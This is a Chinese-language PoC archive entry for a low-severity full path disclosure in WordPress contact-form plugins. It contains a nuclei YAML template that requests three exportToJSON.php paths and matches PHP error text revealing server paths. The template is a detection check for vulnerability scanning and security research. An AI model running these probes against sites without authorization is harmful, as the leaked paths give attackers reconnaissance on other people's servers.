---
title: 'wp-contact-form-fpd: WordPress Contact Form - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Contact Form
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-contact-form-fpd.yaml
biupoc_url: https://poc.biu.life/ti/ShkqDgre2DRkrwngalfTeCgxKaB6fay-dYReWdPSoifZywljhY14B4y1PH80ZjIhCspr6FWrAfB1yQmomA87ZDQsrAL6TJbv_NaFb2hrrJscZfRA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-contact-form-fpd.yaml
- https://cve.imfht.com/poc_detail/173332fd27005ad71a436f376ca4f4195c1381de?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/95ea1f60ef4bea5c0d336d62596d7177fd22802c
---

# wp-contact-form-fpd: WordPress Contact Form - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ShkqDgre2DRkrwngalfTeCgxKaB6fay-dYReWdPSoifZywljhY14B4y1PH80ZjIhCspr6FWrAfB1yQmomA87ZDQsrAL6TJbv_NaFb2hrrJscZfRA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Contact Form
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Contact Form plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-contact-form-fpd

info:
  name: WordPress Contact Form - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    WordPress Contact Form plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  metadata:
    max-request: 2
    verified: false
    publicwww-query: "/plugins/flamix-bitrix24-and-contact-forms-7-integrations/"
  tags: wordpress,fpd,contact-form,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/flamix-bitrix24-and-contact-forms-7-integrations/includes/vendor/mobiledetect/mobiledetectlib/export/exportToJSON.php"
      - "{{BaseURL}}/wp-content/plugins/cf7-salesforce/vendor/mobiledetect/mobiledetectlib/export/exportToJSON.php"
      - "{{BaseURL}}/concrete/vendor/mobiledetect/mobiledetectlib/export/exportToJSON.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains_any(body, "plugins/flamix-bitrix24","plugins/cf7-salesforce","mobiledetect/mobiledetectlib")'
          - 'contains_any(body, "Fatal error", "Uncaught Error:","Done. Check")'
        condition: and
# digest: 4a0a00473045022016c72e51a884e2d99f139f9f632a965dd1c3424720b7bf8c5d01eab2a9003566022100d9e97159fc538d7eaa8c5683dd8f0e5b409edfb120683fca907395c5c7378218:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-contact-form-fpd-wordpress-contact-form-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-contact-form-fpd-wordpress-contact-form-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-contact-form-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-contact-form-fpd.yaml
- https://cve.imfht.com/poc_detail/173332fd27005ad71a436f376ca4f4195c1381de?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/95ea1f60ef4bea5c0d336d62596d7177fd22802c
